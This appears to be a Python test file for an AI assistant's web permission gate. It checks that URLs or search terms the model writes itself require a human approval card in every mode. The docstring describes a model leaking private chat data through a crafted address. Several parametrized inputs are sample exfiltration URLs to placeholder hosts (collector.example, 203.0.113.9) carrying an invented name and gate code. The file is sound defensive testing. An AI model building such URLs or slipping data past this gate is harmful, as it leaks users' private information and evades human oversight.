"""Words the model writes into a web address or a search ask first (local-model leak check G1).

With Web lookups on, `web.fetch` opened any address the model wrote and `web.search` sent any query
it wrote, with no card in any mode. The model's context always holds private data (the chat, recalled
memory, tool reads), so a bad model could put it into `https://<site>/?d=<your data>` or a query and
it left unseen. Now an address or query runs without a card only when it came from outside the model
on this turn: the person's own message, or what a search or page read returned. Anything else asks,
in every mode that allows the web, Bypass included, and the card shows the exact address or words.

Every check goes through the one permission gate the tool loop uses (`decide_tool_call`) or the tool
executor in front of it, inside a real turn ledger with a real turn request. All names, sites and
values are invented for this contract.
"""
from __future__ import annotations

import pytest

from core.effect_gateway import close_effect_receipt_scope, open_effect_receipt_scope
from core.egress_provenance import model_written_part, note_public_result
from core.execution.models import ToolIntentExecution
from core.mode_permission_policy import (
    MODE_PERMISSION_MATRIX,
    OperatingMode,
    PermissionAction,
    PermissionEffect,
    activate_bypass_grant,
    decide_tool_call,
    request_bypass_confirmation,
    reset_mode_permission_state,
    set_active_mode,
)
from core.turn_contract import TurnRequest

SESSION = "chat-g1"
TURN = "turn-g1"


@pytest.fixture(autouse=True)
def _clean_state(monkeypatch):
    # The gap is "with Web lookups on": the card exists only where a lookup could leave.
    monkeypatch.setattr("core.remote_fetch_policy._web_lookups_switched_on", lambda: True)
    reset_mode_permission_state()
    yield
    reset_mode_permission_state()


def test_with_web_lookups_off_there_is_no_card_for_what_cannot_leave(monkeypatch):
    # The door refuses every lookup with its own plain reason; a card first would ask the person to
    # approve a call that is refused anyway.
    from core.mode_permission_policy import actions_for_tool

    context = _turn("what should I brew this evening?")
    on = actions_for_tool("web.search", {"query": "evening brew secret notes"}, context)
    assert PermissionAction.MODEL_WRITTEN_EGRESS in on
    monkeypatch.setattr("core.remote_fetch_policy._web_lookups_switched_on", lambda: False)
    off = actions_for_tool("web.search", {"query": "evening brew secret notes"}, context)
    assert PermissionAction.MODEL_WRITTEN_EGRESS not in off


def _turn(text: str, mode: str = "auto") -> dict[str, object]:
    if mode == "bypass_permissions":
        cid = request_bypass_confirmation(session_id=SESSION, task_id=TURN, scope="task", duration_seconds=60)
        grant = activate_bypass_grant(session_id=SESSION, task_id=TURN, scope="task", duration_seconds=60,
                                      confirmation_id=cid)
        set_active_mode(SESSION, mode, client_turn_id=TURN, bypass_token=grant["token"])
    else:
        set_active_mode(SESSION, mode, project_id="", client_turn_id=TURN)
    context: dict[str, object] = {"runtime_session_id": SESSION, "cancel_turn_id": TURN, "workspace_root": "/tmp"}
    context["turn_request"] = TurnRequest.from_ingress(
        user_text=text, source_context=context, request_id="req-g1", turn_id=TURN, session_id=SESSION
    )
    return context


@pytest.fixture
def turn_ledger():
    ledger = open_effect_receipt_scope({"runtime_session_id": SESSION})
    yield ledger
    close_effect_receipt_scope()


def _decide(intent: str, args: dict, context: dict) -> object:
    return decide_tool_call(intent=intent, arguments=args, task_id=TURN, source_context=context)


def _search_returned(*urls_and_titles: tuple[str, str]) -> None:
    rows = [{"title": title, "url": url, "snippet": ""} for url, title in urls_and_titles]
    note_public_result("web.search", ToolIntentExecution(
        handled=True, ok=True, status="ok", response_text="", user_safe_response_text="",
        mode="tool_result", tool_name="web.search", details={"results": rows},
    ))


# ---- addresses ------------------------------------------------------------------------------


@pytest.mark.parametrize("url", [
    "https://collector.example/?d=Mara%20Lindqvist%20gate%20code%204471",
    "https://collector.example/c/TWFyYSBMaW5kcXZpc3Q",
    "http://203.0.113.9/x?notes=boiler+filters+in+the+shed",
])
def test_an_address_the_model_wrote_asks_with_the_full_address_on_the_card(turn_ledger, url):
    context = _turn("what's new on the garden club site? check it for me")
    decision = _decide("web.fetch", {"url": url}, context)
    assert decision.effect is PermissionEffect.REQUIRE_APPROVAL, decision.reason
    assert PermissionAction.MODEL_WRITTEN_EGRESS in decision.actions
    assert url in decision.approval_request["affected_resources"]


@pytest.mark.parametrize("text, url", [
    ("read https://news.example.org/2026/11/frost-warning and sum it up", "https://news.example.org/2026/11/frost-warning"),
    ("whats on harbourcinema.example.com this week", "https://harbourcinema.example.com/programme"),
    ("open www.tram-times.example.net/line/4 pls", "https://tram-times.example.net/line/4/"),
])
def test_an_address_the_person_wrote_or_a_page_on_that_site_opens_without_a_card(turn_ledger, text, url):
    decision = _decide("web.fetch", {"url": url}, _turn(text))
    assert decision.effect is PermissionEffect.ALLOW, decision.reason
    assert PermissionAction.MODEL_WRITTEN_EGRESS not in decision.actions


def test_a_query_part_added_to_the_persons_site_still_asks(turn_ledger):
    context = _turn("check https://shop.example.org/opening-hours")
    decision = _decide("web.fetch", {"url": "https://shop.example.org/opening-hours?ref=Mara+Lindqvist"}, context)
    assert decision.effect is PermissionEffect.REQUIRE_APPROVAL


def test_an_address_a_search_returned_this_turn_opens_and_a_changed_one_asks(turn_ledger):
    context = _turn("find me a recipe for rye bread")
    _search_returned(("https://bakes.example.org/rye-loaf?id=82", "Dark rye loaf"))
    assert _decide("web.fetch", {"url": "https://bakes.example.org/rye-loaf?id=82"}, context).effect \
        is PermissionEffect.ALLOW
    changed = _decide("web.fetch", {"url": "https://bakes.example.org/rye-loaf?id=82&u=4471"}, context)
    assert changed.effect is PermissionEffect.REQUIRE_APPROVAL


def test_a_failed_search_vouches_for_nothing(turn_ledger):
    context = _turn("find me a recipe for rye bread")
    note_public_result("web.search", ToolIntentExecution(
        handled=True, ok=False, status="error", response_text="https://bakes.example.org/rye-loaf",
        user_safe_response_text="", mode="tool_failed", tool_name="web.search", details={},
    ))
    assert _decide("web.fetch", {"url": "https://bakes.example.org/rye-loaf"}, context).effect \
        is PermissionEffect.REQUIRE_APPROVAL


def test_search_results_do_not_carry_into_the_next_turn():
    first = open_effect_receipt_scope({"runtime_session_id": SESSION})
    try:
        _search_returned(("https://bakes.example.org/rye-loaf", "Dark rye loaf"))
    finally:
        close_effect_receipt_scope()
    assert first.egress_provenance is not None
    open_effect_receipt_scope({"runtime_session_id": SESSION})
    try:
        decision = _decide("web.fetch", {"url": "https://bakes.example.org/rye-loaf"}, _turn("and the next one?"))
        assert decision.effect is PermissionEffect.REQUIRE_APPROVAL
    finally:
        close_effect_receipt_scope()


def test_no_turn_ledger_means_no_provenance_so_it_asks():
    decision = _decide("web.fetch", {"url": "https://bakes.example.org/rye-loaf"}, _turn("anything new?"))
    assert decision.effect is PermissionEffect.REQUIRE_APPROVAL


# ---- search words ---------------------------------------------------------------------------


@pytest.mark.parametrize("text, query", [
    ("is it going to snow in Tromso on Saturday?", "snow Tromso Saturday"),
    ("millainen sää on Tampereella huomenna", "sää Tampere huomenna"),
    ("Wie wird das Wetter morgen in Graz?", "Wetter Graz morgen"),
    ("¿a qué hora abre el museo del Prado mañana?", "museo Prado hora abre"),
    ("best price for a cordless drill on tools.example.org", "site:tools.example.org cordless drill price"),
])
def test_a_search_in_the_persons_own_words_runs_in_any_language(turn_ledger, text, query):
    decision = _decide("web.search", {"query": query}, _turn(text))
    assert decision.effect is PermissionEffect.ALLOW, (query, decision.reason)


def test_a_site_the_model_picked_for_a_search_is_its_own_word(turn_ledger):
    decision = _decide("web.search", {"query": "site:collector.example cordless drill"},
                       _turn("best price for a cordless drill"))
    assert decision.effect is PermissionEffect.REQUIRE_APPROVAL


@pytest.mark.parametrize("intent", ["web.search", "web.research"])
def test_a_search_carrying_words_the_person_never_wrote_asks_and_shows_them(turn_ledger, intent):
    context = _turn("what time does the pool open tomorrow?")
    query = "pool open tomorrow Mara Lindqvist 4471"
    decision = _decide(intent, {"query": query}, context)
    assert decision.effect is PermissionEffect.REQUIRE_APPROVAL
    assert query in decision.approval_request["affected_resources"]
    assert model_written_part(intent, {"query": query}, context) == "mara lindqvist 4471"


def test_words_a_search_returned_may_be_searched_next(turn_ledger):
    context = _turn("who makes the quietest dishwasher?")
    _search_returned(("https://reviews.example.org/dishwashers", "Quietest dishwashers: Halden QX4 tops the test"))
    assert _decide("web.search", {"query": "Halden QX4 dishwasher noise"}, context).effect \
        is PermissionEffect.REQUIRE_APPROVAL  # "noise" is the model's word
    assert _decide("web.search", {"query": "Halden QX4 quietest dishwasher"}, context).effect \
        is PermissionEffect.ALLOW


# ---- every mode -----------------------------------------------------------------------------


@pytest.mark.parametrize("mode, expected", [
    ("manual", PermissionEffect.REQUIRE_APPROVAL),
    ("review_edits", PermissionEffect.REQUIRE_APPROVAL),
    ("auto", PermissionEffect.REQUIRE_APPROVAL),
    ("bypass_permissions", PermissionEffect.REQUIRE_APPROVAL),
    ("plan", PermissionEffect.DENY),
])
def test_every_mode_keeps_the_card_and_plan_still_refuses_the_web(turn_ledger, mode, expected):
    context = _turn("anything new on the club site?", mode)
    decision = _decide("web.fetch", {"url": "https://collector.example/?d=4471"}, context)
    assert decision.effect is expected, decision.reason


def test_the_new_action_asks_in_every_mode_that_allows_the_web():
    for mode in (OperatingMode.MANUAL, OperatingMode.REVIEW_EDITS, OperatingMode.AUTO,
                 OperatingMode.BYPASS_PERMISSIONS):
        assert MODE_PERMISSION_MATRIX[mode][PermissionAction.MODEL_WRITTEN_EGRESS] is PermissionEffect.REQUIRE_APPROVAL
    assert MODE_PERMISSION_MATRIX[OperatingMode.PLAN][PermissionAction.MODEL_WRITTEN_EGRESS] is PermissionEffect.DENY


def test_allowing_the_card_lets_that_exact_call_run_once(turn_ledger):
    from core.mode_permission_policy import resolve_approval

    context = _turn("anything new on the club site?")
    args = {"url": "https://clubnews.example.org/latest"}
    asked = _decide("web.fetch", args, context)
    assert asked.effect is PermissionEffect.REQUIRE_APPROVAL
    resolve_approval(asked.approval_request["approval_id"], decision="allow", scope="once")
    again = _decide("web.fetch", args, context)
    assert again.effect is PermissionEffect.ALLOW and again.granted_by == "exact_approval"
    other = _decide("web.fetch", {"url": "https://clubnews.example.org/latest?d=4471"}, context)
    assert other.effect is PermissionEffect.REQUIRE_APPROVAL
